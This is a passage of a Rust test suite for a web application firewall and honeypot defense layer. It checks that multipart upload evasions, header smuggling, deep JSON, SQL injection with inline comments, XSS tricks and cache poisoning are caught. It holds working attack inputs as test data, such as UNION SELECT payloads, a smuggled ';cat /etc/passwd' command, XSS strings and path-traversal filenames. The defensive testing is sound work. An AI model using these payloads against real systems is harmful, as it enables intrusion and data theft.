            if verify_canary_token(&secret, name, &tok, *ts + 601, 600) {
                return Err("expired canary token verified past max_age".into());
            }
            // Flip last hex digit -> must fail HMAC.
            let mut bad = tok.clone();
            let c = bad.pop().unwrap();
            bad.push(if c == 'a' { 'b' } else { 'a' });
            if verify_canary_token(&secret, name, &bad, *ts + 10, 600) {
                return Err(format!("tampered canary token {bad:?} passed verify"));
            }
            Ok(())
        },
    );
}

#[test]
fn security_audit_bypasses_fixed_multipart_cookie_ct_json_depth_and_locks() {
    use crate::defense::{
        evaluate, evaluate_at,
        gossip::{
            derive_canary_key, derive_gossip_key, sign_canary_token_with_nonce, verify_canary_token,
        },
        taint::{
            FeedbackTrigger, IpKey, ResponseFeedbackTracker, TaintKeyMode, discriminator_hash,
        },
    };

    let mut pol = full_owasp_policy(DefenseMode::Enforce);
    pol.waf.paranoia_level = 2;
    pol.deception.decoy_packs = vec!["cloud-creds".into()];
    let compiled = pol.compile(Some("hp:80".into()), None).unwrap();

    // 1. SEC-4: Multipart bypasses (RFC 5987 filename*=, percent-encoding, double filename=, trailing dot/space, 200 blank lines).
    let multipart_evasions: Vec<(&str, Vec<u8>)> = vec![
        (
            "rfc5987",
            b"--b\r\nContent-Disposition: form-data; name=\"f\"; filename*=UTF-8''shell.php\r\n\r\nx\r\n--b--\r\n".to_vec(),
        ),
        (
            "percent-encoded-ext",
            b"--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"avatar.%70hp.jpg\"\r\n\r\nx\r\n--b--\r\n".to_vec(),
        ),
        (
            "percent-encoded-traversal",
            b"--b\r\nContent-Disposition: form-data; name=\"f\"; filename*=UTF-8''..%2f..%2fetc%2fcron.d%2fpwn\r\n\r\nx\r\n--b--\r\n".to_vec(),
        ),
        (
            "dual-filename-param",
            b"--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"ok.txt\"; filename=\"evil.jsp\"\r\n\r\nx\r\n--b--\r\n".to_vec(),
        ),
        (
            "trailing-dot-space",
            b"--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"shell.php. \"\r\n\r\nx\r\n--b--\r\n".to_vec(),
        ),
        (
            "200-blank-lines-prefix",
            format!(
                "--b\r\n{}Content-Disposition: form-data; name=\"f\"; filename=\"late.aspx\"\r\n\r\nx\r\n--b--\r\n",
                "\r\n".repeat(200)
            )
            .into_bytes(),
        ),
    ];
    for (label, body) in multipart_evasions {
        let v = evaluate(
            &compiled,
            "r1",
            &make_req_raw(
                "198.51.100.51",
                "POST",
                "/upload",
                "",
                &[("content-type", "multipart/form-data; boundary=b")],
                Some(&body),
            ),
            None,
            &TaintTable::new(64),
            Instant::now(),
        );
        assert!(
            v.hits.iter().any(|h| h.id == "WAF-UPLOAD-001"),
            "multipart evasion {label} bypassed WAF-UPLOAD-001: {:?}",
            v.hits
        );
    }

    // 2. SEC-5: Duplicate-cookie shadowing (`Cookie: rgnix_canary=bogus; rgnix_canary=cnry_REAL` & HTTP/2 multi-Cookie headers).
    let now_u = 1_800_000_000u64;
    let tt = TaintTable::with_cluster_key(128, [0x77u8; 32]);
    let real_tok = sign_canary_token_with_nonce(tt.cluster_key(), "rgnix_canary", now_u, 99);
    let mut multi_hdr = BTreeMap::new();
    multi_hdr.insert(
        "cookie".into(),
        vec![
            "rgnix_canary=bogus_shadow".into(),
            format!("session=abc; rgnix_canary={real_tok}"),
        ],
    );
    let req_dup_cookie = RequestData {
        method: "GET".into(),
        host: "app.example.test".into(),
        path: "/api/orders".into(),
        headers: crate::script::RequestHeaders::from_multi(multi_hdr),
        remote_addr: "203.0.113.150".into(),
        ..Default::default()
    };
    let v_ck = evaluate_at(
        &compiled,
        "r1",
        &req_dup_cookie,
        None,
        &tt,
        Instant::now(),
        now_u + 30,
    );
    assert_eq!(v_ck.effective_action, DefenseAction::Honeypot);
    assert!(v_ck.tags.contains("canary"));

    // 3. SEC-8: Multiple `Content-Type` headers smuggling `image/png` after `application/json` MUST NOT skip WAF.
    let mut ct_smuggle = BTreeMap::new();
    ct_smuggle.insert(
        "content-type".into(),
        vec!["application/json".into(), "image/png".into()],
    );
    let req_ct = RequestData {
        method: "POST".into(),
        host: "app.example.test".into(),
        path: "/api/orders".into(),
        headers: crate::script::RequestHeaders::from_multi(ct_smuggle),
        remote_addr: "203.0.113.151".into(),
        body: Some(crate::body::BodyView {
            bytes: bytes::Bytes::from_static(
                br#"{"q":"1' UNION SELECT password FROM users--","cmd":";cat /etc/passwd"}"#,
            ),
            complete: true,
        }),
        ..Default::default()
    };
    let v_ct = evaluate(
        &compiled,
        "r1",
        &req_ct,
        None,
        &TaintTable::new(64),
        Instant::now(),
    );
    assert_eq!(
        v_ct.effective_action,
        DefenseAction::Block,
        "multi Content-Type smuggling must never skip body WAF"
    );

    // 4. SEC-9: >128-level nested JSON (exceeding serde_json recursion limit!) STILL triggers PL2 WAF-EVASION-002 + Raw fallback.
    let deep150 = format!("{}\"' OR 1=1--\"{}", "{\"a\":".repeat(150), "}".repeat(150));
    let v_deep150 = evaluate(
        &compiled,
        "r1",
        &make_req_raw(
            "203.0.113.152",
            "POST",
            "/api/filter",
            "",
            &[("content-type", "application/json")],
            Some(deep150.as_bytes()),
        ),
        None,
        &TaintTable::new(64),
        Instant::now(),
    );
    assert!(v_deep150.tags.contains("json_depth_overflow"));
    assert!(v_deep150.hits.iter().any(|h| h.id == "WAF-EVASION-002"));
    assert!(
        v_deep150.hits.iter().any(|h| h.ruleset == "sqli"),
        "raw fallback must still detect SQLi inside >128-depth JSON"
    );

    // 5. SEC-2: PolicyLocked & diff_policies catch keyMode, decoyPack overwrite, responseFeedback.windowSecs, skipContentTypes, taint.ttl.
    let mut gw_lock = full_owasp_policy(DefenseMode::Enforce);
    gw_lock.locked = true;
    gw_lock.taint.response_feedback.enabled = true;
    gw_lock.taint.response_feedback.window_secs = 60;
    gw_lock.deception.decoy_packs = vec!["cloud-creds".into()];

    let mut rt_key = gw_lock.clone();
    rt_key.taint.key_mode = TaintKeyMode::IpHeader;
    rt_key.taint.key_header = Some("X-Attacker-Nonce".into());
    assert!(DefensePolicy::merge_gateway_and_route(&gw_lock, &rt_key).is_err());

    let mut rt_pack = gw_lock.clone();
    rt_pack.deception.decoys.push(DecoySpec {
        name: "pack-cloud-creds".into(),
        match_paths: vec!["/never-hit".into()],
        action: DecoyAction::Decoy,
        taint_points: 0,
        ..Default::default()
    });
    assert!(DefensePolicy::merge_gateway_and_route(&gw_lock, &rt_pack).is_err());

    let mut rt_win = gw_lock.clone();
    rt_win.taint.response_feedback.window_secs = 5;
    assert!(DefensePolicy::merge_gateway_and_route(&gw_lock, &rt_win).is_err());

    for axis in 0..4 {
        let mut weakened = gw_lock.clone();
        match axis {
            0 => weakened
                .waf
                .body_inspect
                .skip_content_types
                .push("text/plain".into()),
            1 => weakened.taint.ttl = "10s".into(),
            2 => weakened.taint.response_feedback.window_secs = 10,
            _ => {
                weakened.taint.key_mode = TaintKeyMode::IpUa;
            }
        }
        assert!(
            cli::diff_policies(&gw_lock, &weakened).is_downgrade,
            "diff_policies missed weakening axis {axis}"
        );
    }

    // 6. SEC-6: Composite ResponseFeedbackTracker isolates clients behind same NAT IP.
    let rf = ResponseFeedbackTracker::default();
    let nat_ip: IpAddr = "198.51.100.9".parse().unwrap();
    let evil_disc = discriminator_hash("EvilScanner/1.0");
    let good_disc = discriminator_hash("Mozilla/5.0");
    let t0 = Instant::now();
    for i in 0..5 {
        let res = rf.observe_composite(
            TaintScope::Gateway,
            0,
            Some(nat_ip),
            evil_disc,
            false,
            404,
            Duration::from_secs(60),
            5,
            5,
            t0 + Duration::from_millis(i),
        );
        if i == 4 {
            assert_eq!(res, Some(FeedbackTrigger::NotFoundBurst));
        } else {
            assert_eq!(res, None);
        }
    }
    assert_eq!(
        rf.observe_composite(
            TaintScope::Gateway,
            0,
            Some(nat_ip),
            good_disc,
            false,
            404,
            Duration::from_secs(60),
            5,
            5,
            t0 + Duration::from_millis(10),
        ),
        None
    );

    // 7. SEC-3: Domain separation, 48-bit canary timestamp (> u32::MAX), & remote reserved IP rejection.
    let master = [0xABu8; 32];
    assert_ne!(derive_gossip_key(&master), derive_canary_key(&master));
    let far_future = u64::from(u32::MAX) + 10_000;
    let fut_tok = sign_canary_token_with_nonce(&master, "rgnix_canary", far_future, 7);
    assert!(verify_canary_token(
        &master,
        "rgnix_canary",
        &fut_tok,
        far_future + 10,
        600
    ));
    let tt_rem = TaintTable::new(64);
    tt_rem.apply_remote_record(
        TaintScope::Gateway,
        0,
        IpKey::V4(u32::from(std::net::Ipv4Addr::LOCALHOST)),
        0,
        TaintLevel::Banned,
        100,
        Duration::from_secs(60),
        Instant::now(),
    );
    tt_rem.apply_remote_record(
        TaintScope::Gateway,
        0,
        IpKey::COOKIE_SENTINEL,
        0,
        TaintLevel::Banned,
        100,
        Duration::from_secs(60),
        Instant::now(),
    );
    assert_eq!(
        tt_rem.stats().gateway_entries,
        0,
        "reserved/invalid remote IPs must be rejected"
    );

    // 8. SEC-1 & STAB-3: Admin URL smuggling, K8s name path traversal, wrong apiVersion, duplicate Gateway.
    assert!(cli::admin_taint_list("http://user:pass@127.0.0.1:9090", None, None, 10).is_err());
    assert!(cli::admin_taint_list("http://127.0.0.1:9090/v1?all=true", None, None, 10).is_err());
    assert!(cli::inspect_k8s("edge", "../escape").is_err());
    assert!(cli::wait_k8s("edge", "BAD_NAME", "deadbeef", 1, 1).is_err());
    assert!(
        cli::parse_policy_documents(
            "apiVersion: rgnix.io/v99\nkind: SecurityPolicy\nmetadata: {name: x, namespace: edge}\nspec:\n  targetRefs: [{kind: Gateway, name: edge}]\n"
        )
        .is_err()
    );
    let dup_gw = r#"
apiVersion: rgnix.io/v1beta1
kind: SecurityPolicy
metadata: { name: gw1, namespace: edge }
spec: { targetRefs: [{ kind: Gateway, name: edge }], mode: enforce }
---
apiVersion: rgnix.io/v1beta1
kind: SecurityPolicy
metadata: { name: gw2, namespace: edge }
spec: { targetRefs: [{ kind: Gateway, name: edge }], mode: enforce }
"#;
    let dup_rep = cli::verify_manifest(
        &cli::parse_policy_documents(dup_gw).unwrap(),
        None,
        &[],
        &[],
    );
    assert!(!dup_rep.ok && dup_rep.diagnostics.iter().any(|d| d.contains("Conflicted")));

    // 9. STAB-2: Hit cap <= 64 on huge multi-param attack & broad forensic header redaction.
    let big_q = (0..100)
        .map(|i| format!("p{i}=1'+UNION+SELECT+1--<script>alert(1)</script>"))
        .collect::<Vec<_>>()
        .join("&");
    let req_big = make_req_raw(
        "203.0.113.153",
        "GET",
        "/search",
        &big_q,
        &[
            ("x-amz-security-token", "aws-secret-tok"),
            ("private-token", "glpat-secret"),
            ("x-custom-secret", "top-secret"),
            ("user-agent", "Mozilla/5.0"),
        ],
        None,
    );
    let v_big = evaluate(
        &compiled,
        "r1",
        &req_big,
        None,
        &TaintTable::new(64),
        Instant::now(),
    );
    assert_eq!(v_big.effective_action, DefenseAction::Block);
    assert!(
        v_big.hits.len() <= 64,
        "hit list must be capped at 64, got {}",
        v_big.hits.len()
    );
    let ev = crate::defense::forensic::build_forensic_event("r1", &req_big, &v_big, &pol.forensic);
    let hdr_s = ev.headers.as_deref().unwrap_or("");
    assert!(!hdr_s.contains("aws-secret-tok"));
    assert!(!hdr_s.contains("glpat-secret"));
    assert!(!hdr_s.contains("top-secret"));
    assert!(hdr_s.contains("Mozilla/5.0"));
}

#[test]
fn prop_inv_list_top_matches_full_sort_and_multipart_evasion_caught() {
    use crate::defense::waf::detect_dangerous_multipart_filename;

    forall(
        "inv_list_top_matches_full_sort_and_multipart_evasion_caught",
        cases(128),
        |rng| {
            let n = rng.range_u64(5, 80) as usize;
            let k = rng.range_u64(1, 20) as usize;
            let mut scores = Vec::with_capacity(n);
            for _ in 0..n {
                scores.push(rng.range_u64(1, 50) as u32);
            }
            let ext_idx = rng.range_u64(0, 7) as usize;
            let style = rng.range_u64(0, 4) as usize;
            (scores, k, (ext_idx, style))
        },
        |(scores, k, (ext_idx, style))| {
            let tt = TaintTable::new(4096);
            let now = Instant::now();
            let mut expected: Vec<(TaintLevel, u32)> = Vec::with_capacity(scores.len());
            for (i, &sc) in scores.iter().enumerate() {
                let ip: IpAddr = format!("198.51.100.{}", (i % 250) + 1).parse().unwrap();
                let lvl = if sc >= 25 {
                    TaintLevel::Banned
                } else if sc >= 10 {
                    TaintLevel::Trapped
                } else {
                    TaintLevel::Suspicious
                };
                tt.record(
                    ip,
                    0,
                    TaintScope::Gateway,
                    sc,
                    lvl,
                    10,
                    25,
                    Duration::from_secs(600),
                    "prop",
                    now,
                );
                expected.push((lvl, sc));
            }
            expected.sort_by(|a, b| b.cmp(a));
            expected.truncate(*k);
            let got = tt.list_top(*k, now);
            let got_pairs: Vec<(TaintLevel, u32)> =
                got.iter().map(|e| (e.level, e.score)).collect();
            if got_pairs != expected {
                return Err(format!(
                    "list_top({k}) mismatch: {got_pairs:?} != {expected:?}"
                ));
            }
            const EXTS: &[&str] = &["php", "phtml", "jsp", "aspx", "exe", "sh", "cgi", "ps1"];
            let ext = EXTS[*ext_idx];
            let line = match *style {
                0 => {
                    format!("Content-Disposition: form-data; name=\"f\"; filename=\"a.{ext}.jpg\"")
                }
                1 => {
                    format!("Content-Disposition: form-data; name=\"f\"; filename*=UTF-8''a.{ext}")
                }
                2 => {
                    format!("Content-Disposition: form-data; name=\"f\"; filename=\"a.%2e{ext}. \"")
                }
                3 => format!(
                    "Content-Disposition: form-data; name=\"f\"; filename=\"ok.png\"; filename=\"x.{ext}\""
                ),
                _ => format!(
                    "Content-Disposition: form-data; name=\"f\"; filename=\"..%2f{ext}.txt\""
                ),
            };
            if detect_dangerous_multipart_filename(&line).is_none() {
                return Err(format!("multipart evasion missed: {line}"));
            }
            Ok(())
        },
    );
}

#[tokio::test]
async fn round2_live_honeypot_cache_isolation_tunnel_reject_and_forensic_mirror() {
    use crate::model::*;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    // 1. Production backend with cacheable 200 responses and a hit counter.
    let prod_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let prod_hits_bg = prod_hits.clone();
    let prod_addr = spawn_http_responder(move |_| {
        let n = prod_hits_bg.fetch_add(1, std::sync::atomic::Ordering::SeqCst) + 1;
        http_reply(
            "200 OK",
            "Cache-Control: public, max-age=300\r\n",
            &format!("PROD_VAL_{n}"),
        )
    })
    .await;

    // 2. Honeypot backend also emitting Cache-Control: public, max-age=300 to prove cache poisoning is blocked.
    let hp_addr = spawn_http_responder(|_| {
        http_reply(
            "200 OK",
            "Cache-Control: public, max-age=300\r\n",
            "HONEYPOT_POISON_DATA",
        )
    })
    .await;

    // 3. Forensic mirror collector (must receive POST attack even when experiment MirrorGuard only allows GET).
    let fm_seen: Arc<std::sync::Mutex<Vec<String>>> = Arc::new(std::sync::Mutex::new(Vec::new()));
    let fm_seen_bg = fm_seen.clone();
    let fm_addr = spawn_http_responder(move |req| {
        fm_seen_bg.lock().unwrap().push(req);
        http_reply("200 OK", "", "OK")
    })
    .await;

    // Build standalone config with parent + child defense policies (verifies R2-SEC-5 multi-file watch)
    // and an active proxy_cache zone.
    let dir = tempfile::tempdir().unwrap();
    let gw_pol_path = dir.path().join("gw_defense.json");
    let rt_pol_path = dir.path().join("route_defense.json");
    let mut gw_pol = full_owasp_policy(DefenseMode::Enforce);
    gw_pol.deception.honeypot_backend = Some("hp".into());
    gw_pol.forensic.mirror_backend = Some("fm".into());
    gw_pol.waf.thresholds.forensic_mirror = 5;
    gw_pol.waf.thresholds.honeypot = 10;
    gw_pol.waf.thresholds.block = 25;
    std::fs::write(&gw_pol_path, serde_json::to_string_pretty(&gw_pol).unwrap()).unwrap();

    let mut rt_pol = gw_pol.clone();
    rt_pol.waf.extra_headers.push("x-probe".into());
    rt_pol.waf.custom_rules.push(CustomRuleSpec {
        id: "FORENSIC-PROBE".into(),
        targets: vec!["header:x-probe".into()],
        pattern: "trigger-forensic".into(),
        score: 6,
        severity: Severity::Medium,
        case_insensitive: true,
        ..Default::default()
    });
    std::fs::write(&rt_pol_path, serde_json::to_string_pretty(&rt_pol).unwrap()).unwrap();

    let (sock, proxy_addr, _) = TestProxy::bind_sock();

    let conf_path = dir.path().join("rgnix.conf");
    let conf = format!(
        r#"
http {{
    proxy_cache_path {cache_dir} keys_zone=main:1m max_size=4m;
    upstream prod {{ server {prod_addr}; }}
    upstream hp {{ server {hp_addr}; }}
    upstream fm {{ server {fm_addr}; }}
    server {{
        listen {proxy_addr};
        server_name cache.example.test;
        set_real_ip_from 127.0.0.1/32;
        real_ip_header X-Forwarded-For;
        rgnix_defense_policy {gw_pol};
        location / {{
            rgnix_defense_policy {rt_pol};
            proxy_cache main;
            proxy_cache_valid 200 5m;
            proxy_pass http://prod;
        }}
    }}
}}
"#,
        cache_dir = dir.path().join("cache").display(),
        gw_pol = gw_pol_path.display(),
        rt_pol = rt_pol_path.display(),
    );
    std::fs::write(&conf_path, conf).unwrap();
    let compiler = crate::script::Compiler::new().unwrap();
    let mut snap = crate::config::load(&conf_path, &compiler, 1).unwrap();

    // R2-SEC-5: BOTH parent (gw_defense.json) and child (route_defense.json) must be watched!
    assert!(
        snap.watched_defense_files.contains(&gw_pol_path),
        "parent defense policy file was lost from watched_defense_files: {:?}",
        snap.watched_defense_files
    );
    assert!(
        snap.watched_defense_files.contains(&rt_pol_path),
        "child defense policy file missing from watched_defense_files"
    );

    // Attach a read-only experiment MirrorGuard (allowed_methods = ["GET"]) to prove R2-CRIT-2:
    // L1 forensic mirror must still fire on POST attacks independently of experiment MirrorGuard.
    let route = Arc::make_mut(&mut snap.hosts[0].routes[0]);
    route.settings.experiment.mirror_guard = Some(MirrorGuard {
        allowed_methods: vec!["GET".into()],
        ..Default::default()
    });

    let listener_cfg = snap.listeners[0].clone();
    let proxy = TestProxy::start(snap, listener_cfg, sock).await;

    // R2-CRIT-1a: Trap attacker via /.env decoy, then attacker requests /cached-item -> honeypot MUST NOT poison cache.
    let r_decoy = proxy
        .send_raw("GET /.env HTTP/1.1\r\nHost: cache.example.test\r\nX-Forwarded-For: 198.51.100.77\r\nConnection: close\r\n\r\n")
        .await;
    assert!(r_decoy.contains("200 OK"), "decoy reply: {r_decoy}");

    let r_atk1 = proxy
        .send_raw("GET /cached-item HTTP/1.1\r\nHost: cache.example.test\r\nX-Forwarded-For: 198.51.100.77\r\nConnection: close\r\n\r\n")
        .await;
    assert!(
        r_atk1.contains("HONEYPOT_POISON_DATA"),
        "trapped attacker must divert to honeypot: {r_atk1}"
    );
    assert_eq!(prod_hits.load(std::sync::atomic::Ordering::SeqCst), 0);

    // Benign user requests /cached-item -> MUST get fresh PROD_VAL_1 (not poisoned honeypot cache entry!).
    let r_ben1 = proxy
        .send_raw("GET /cached-item HTTP/1.1\r\nHost: cache.example.test\r\nX-Forwarded-For: 198.51.100.88\r\nConnection: close\r\n\r\n")
        .await;
    assert!(
        r_ben1.contains("PROD_VAL_1"),
        "benign user must NOT receive poisoned honeypot response: {r_ben1}"
    );
    assert_eq!(prod_hits.load(std::sync::atomic::Ordering::SeqCst), 1);

    // Second benign user gets cache HIT (prod_hits remains 1).
    let r_ben2 = proxy
        .send_raw("GET /cached-item HTTP/1.1\r\nHost: cache.example.test\r\nX-Forwarded-For: 198.51.100.89\r\nConnection: close\r\n\r\n")
        .await;
    assert!(
        r_ben2.contains("PROD_VAL_1"),
        "expected cached prod: {r_ben2}"
    );
    assert_eq!(
        prod_hits.load(std::sync::atomic::Ordering::SeqCst),
        1,
        "second benign GET should hit cache"
    );

    // R2-CRIT-1b: Now that cache is warm, trapped attacker requesting /cached-item MUST still get honeypot, NOT cached PROD_VAL_1!
    let r_atk2 = proxy
        .send_raw("GET /cached-item HTTP/1.1\r\nHost: cache.example.test\r\nX-Forwarded-For: 198.51.100.77\r\nConnection: close\r\n\r\n")
        .await;
    assert!(
        r_atk2.contains("HONEYPOT_POISON_DATA"),
        "trapped attacker must bypass warm production cache: {r_atk2}"
    );

    // R2-CRIT-1c: Trapped attacker sending POST /cached-item MUST NOT invalidate production cache!
    let r_atk_post = proxy
        .send_raw("POST /cached-item HTTP/1.1\r\nHost: cache.example.test\r\nX-Forwarded-For: 198.51.100.77\r\nContent-Length: 4\r\nConnection: close\r\n\r\nping")
        .await;
    assert!(r_atk_post.contains("HONEYPOT_POISON_DATA"));
    let r_ben3 = proxy
        .send_raw("GET /cached-item HTTP/1.1\r\nHost: cache.example.test\r\nX-Forwarded-For: 198.51.100.89\r\nConnection: close\r\n\r\n")
        .await;
    assert!(r_ben3.contains("PROD_VAL_1"));
    assert_eq!(
        prod_hits.load(std::sync::atomic::Ordering::SeqCst),
        1,
        "trapped attacker POST must NOT invalidate production cache"
    );

    // R2-CRIT-1d: Trapped attacker attempting WebSocket Upgrade MUST fail closed with 403 Forbidden (no honeypot tunnel).
    let r_ws = {
        let mut s = tokio::net::TcpStream::connect(proxy_addr).await.unwrap();
        s.write_all(
            b"GET /ws HTTP/1.1\r\nHost: cache.example.test\r\nX-Forwarded-For: 198.51.100.77\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n",
        )
        .await
        .unwrap();
        let mut buf = [0u8; 1024];
        let n = tokio::time::timeout(Duration::from_secs(3), s.read(&mut buf))
            .await
            .expect("websocket reject timed out")
            .unwrap();
        String::from_utf8_lossy(&buf[..n]).into_owned()
    };
    assert!(
        r_ws.starts_with("HTTP/1.1 403"),
        "trapped WebSocket upgrade must return 403 Forbidden, got: {r_ws}"
    );

    // R2-CRIT-2: L1 forensic mirror MUST fire on a POST attack even though experiment MirrorGuard restricts to ["GET"].
    let r_fm = proxy
        .send_raw("POST /submit HTTP/1.1\r\nHost: cache.example.test\r\nX-Forwarded-For: 198.51.100.90\r\nX-Probe: trigger-forensic\r\nContent-Type: text/plain\r\nContent-Length: 11\r\nConnection: close\r\n\r\nhello-probe")
        .await;
    assert!(
        r_fm.contains("200 OK"),
        "L1 forensic POST pass-through: {r_fm}"
    );
    let mut got_mirror = false;
    for _ in 0..40 {
        if !fm_seen.lock().unwrap().is_empty() {
            got_mirror = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(15)).await;
    }
    assert!(
        got_mirror,
        "L1 forensic mirror must fire on POST even when experiment MirrorGuard only allows GET"
    );
    let mirrored = fm_seen.lock().unwrap()[0].clone();
    assert!(
        mirrored.starts_with("POST /submit")
            && mirrored
                .to_ascii_lowercase()
                .contains("x-rgnix-defense-mirror: true"),
        "unexpected forensic mirror payload: {mirrored}"
    );

    proxy.shutdown().await;
}

#[tokio::test]
async fn round2_waf_bypasses_simulator_fallback_untaint_feedback_and_gossip_ratelimit() {
    use crate::defense::deception::HoneypotFallback;
    use crate::defense::gossip::{TaintGossip, run_gossip_loop};
    use crate::defense::taint::{FeedbackTrigger, ResponseFeedbackTracker, TaintKeyMode};
    use crate::defense::waf::{detect_sqli_with_comments, detect_xss, normalize_bounded};
    use crate::model::*;

    // 1. R2-SEC-3: SQLi arbitrary non-empty inline comments must be caught; benign comments must NOT FP.
    for payload in [
        "1' UN/*a*/ION SE/*b*/LECT password FROM users--",
        "1 UN/*1*/ION SE/*2*/LECT 1,2",
        "1' O/*xyz*/R 1=1--",
        "1' UN/*a*/ION/*b*/SE/*c*/LECT 1,2--",
    ] {
        let n = normalize_bounded(payload, false);
        assert!(
            detect_sqli_with_comments(&n.sql_folded, &n.decoded).is_some(),
            "SQLi inline comment bypass missed: {payload}"
        );
    }
    for benign in [
        "/* css comment */ body { color: blue; }",
        "/api/*/status",
        "hello /* world */ from docs",
    ] {
        let n = normalize_bounded(benign, false);
        assert!(
            detect_sqli_with_comments(&n.sql_folded, &n.decoded).is_none(),
            "benign comment false positive: {benign}"
        );
    }

    // 2. R2-SEC-4: XSS beyond 4 KiB, backtick & VT attribute separators, and data:text/javascript.
    let long_js = format!("{}javascript:alert(1)", "A".repeat(4100));
    for payload in [
        long_js.as_str(),
        "<img src=1`onerror=alert(1)>",
        "<img\x0bonerror=alert(1)>",
        "data:text/javascript,alert(1)",
        "data:application/javascript,alert(1)",
        "1`onerror=alert(1)",
    ] {
        assert!(
            detect_xss(payload).is_some(),
            "XSS evasion bypass missed: {payload}"
        );
    }
    assert!(detect_xss("use `const x = 1` in js").is_none());

    // 3. R2-STAB-1: Simulator must apply onHoneypotUnavailable fallback (Block/Decoy) when honeypot backend is missing/unhealthy.
    for (fb, exp_status, exp_action, exp_kind, exp_fb) in [
        (
            HoneypotFallback::Block,
            403,
            "block",
            "defense_block",
            "block",
        ),
        (
            HoneypotFallback::Decoy,
            200,
            "decoy",
            "defense_decoy",
            "decoy",
        ),
    ] {
        let mut pol = full_owasp_policy(DefenseMode::Enforce);
        pol.deception.on_honeypot_unavailable = fb;
        pol.waf.thresholds.honeypot = 8;
        pol.waf.thresholds.block = 30;
        let compiled = pol
            .compile(Some("missing-hp".into()), Some("fm".into()))
            .unwrap();

        let listener_addr: std::net::SocketAddr = "127.0.0.1:18080".parse().unwrap();
        let route = Arc::new(Route {
            metrics: Default::default(),
            id: "sim/r1".into(),
            namespace: Some("sim".into()),
            tenant: None,
            rollout: None,
            matcher: PathMatch::NginxPrefix("/".into()),
            action: Action::Proxy {
                backend: "prod".into(),
                uri: None,
            },
            settings: Settings {
                defense: Some(compiled),
                ..Default::default()
            },
            script: None,
            plugin_config: None,
            allowed_backends: BTreeMap::new(),
        });
        let mut snap = RuntimeSnapshot::empty(vec![plain_listener(listener_addr)]);
        snap.backends.insert(
            "prod".into(),
            mk_backend(
                "127.0.0.1:19999".parse().unwrap(),
                "prod",
                "prod:80",
                None,
                None,
            ),
        );
        snap.hosts.push(VirtualHost {
            listener: listener_addr,
            names: vec!["sim.example.test".into()],
            default: true,
            ingress: false,
            routes: vec![route],
            rewrites: vec![],
        });
        snap.reindex();

        let sim_in: crate::diagnostics::Simulation = serde_json::from_value(json!({
            "listener": listener_addr,
            "host": "sim.example.test",
            "method": "GET",
            "path": "/search?q=1'+UNION+SELECT+1--",
            "client": "198.51.100.66",
            "repeat": 1
        }))
        .unwrap();
        let out = crate::diagnostics::simulate(&snap, sim_in, false)
            .await
            .unwrap();
        assert_eq!(out["status"], serde_json::json!(exp_status), "out={out}");
        assert_eq!(
            out["defense"]["effective_action"],
            serde_json::json!(exp_action)
        );
        assert_eq!(
            out["defense"]["honeypot_fallback"],
            serde_json::json!(exp_fb)
        );
        assert_eq!(out["outbound"]["kind"], serde_json::json!(exp_kind));
        assert!(
            out["defense"]["tags"]
                .as_array()
                .is_some_and(|a| a.iter().any(|v| v == "sqli")),
            "expected sqli tag in simulation output: {out}"
        );
    }

    // 4. R2-STAB-2: ResponseFeedbackTracker::clear_ip resets partial buckets & clear_ip(0.0.0.0) never wipes COOKIE_SENTINEL.
    let rf = ResponseFeedbackTracker::default();
    let ip: IpAddr = "198.51.100.55".parse().unwrap();
    let now = Instant::now();
    for _ in 0..4 {
        assert_eq!(
            rf.observe(
                TaintScope::Gateway,
                0,
                ip,
                404,
                Duration::from_secs(60),
                5,
                0,
                now
            ),
            None
        );
    }
    assert_eq!(rf.clear_ip(ip, None), 1);
    assert_eq!(
        rf.observe(
            TaintScope::Gateway,
            0,
            ip,
            404,
            Duration::from_secs(60),
            5,
            0,
            now
        ),
        None,
        "cleared IP must not instantly re-taint on next 404"
    );
    for _ in 0..3 {
        assert_eq!(
            rf.observe(
                TaintScope::Gateway,
                0,
                ip,
                404,
                Duration::from_secs(60),
                5,
                0,
                now
            ),
            None
        );
    }
    assert_eq!(
        rf.observe(
            TaintScope::Gateway,
            0,
            ip,
            404,
            Duration::from_secs(60),
            5,
            0,
            now
        ),
        Some(FeedbackTrigger::NotFoundBurst)
    );

    let mut ck_pol = full_owasp_policy(DefenseMode::Enforce);
    ck_pol.taint.key_mode = TaintKeyMode::Cookie;
    ck_pol.taint.key_cookie = Some("sid".into());
    let ck_comp = ck_pol.compile(Some("hp".into()), None).unwrap();
    let tt_ck = TaintTable::new(128);
    let _ = crate::defense::evaluate(
        &ck_comp,
        "r1",
        &make_req_raw(
            "198.51.100.56",
            "GET",
            "/.env",
            "",
            &[("cookie", "sid=keep-me")],
            None,
        ),
        None,
        &tt_ck,
        now,
    );
    assert_eq!(tt_ck.stats().gateway_entries, 1);
    assert_eq!(
        tt_ck.clear_ip("0.0.0.0".parse().unwrap(), None),
        0,
        "0.0.0.0 must never match or wipe COOKIE_SENTINEL entries"
    );
    assert_eq!(tt_ck.stats().gateway_entries, 1);

    // 5. R2-STAB-3: Gossip UDP invalid-packet flood rate-limiter sheds excess packets above per-src cap.
    let tel = crate::telemetry::Telemetry::with_workers(
        crate::otlp::Options {
            otlp_logs_endpoint: None,
            otlp_traces_endpoint: None,
            trace_sample_ratio: 0.0,
        },
        1,
    )
    .unwrap();
    let recv_sock = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let recv_addr = recv_sock.local_addr().unwrap();
    let flood_sock = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let tt_g = Arc::new(TaintTable::new(64));
    let (gossip, rx) = TaintGossip::prepare(recv_addr, recv_addr.port(), vec![], &tt_g);
    let (stop_tx, stop_rx) = tokio::sync::watch::channel(false);
    let task = tokio::spawn(run_gossip_loop(
        recv_sock,
        [0x55u8; 32],
        777,
        tt_g,
        gossip.peers.clone(),
        rx,
        Some(tel.clone()),
        stop_rx,
    ));
    let garbage = [0xAAu8; 88];
    for _ in 0..260 {
        let _ = flood_sock.send_to(&garbage, recv_addr).await;
    }
    let mut saw_rl = false;
    for _ in 0..40 {
        let rl = tel
            .defense_gossip_packets
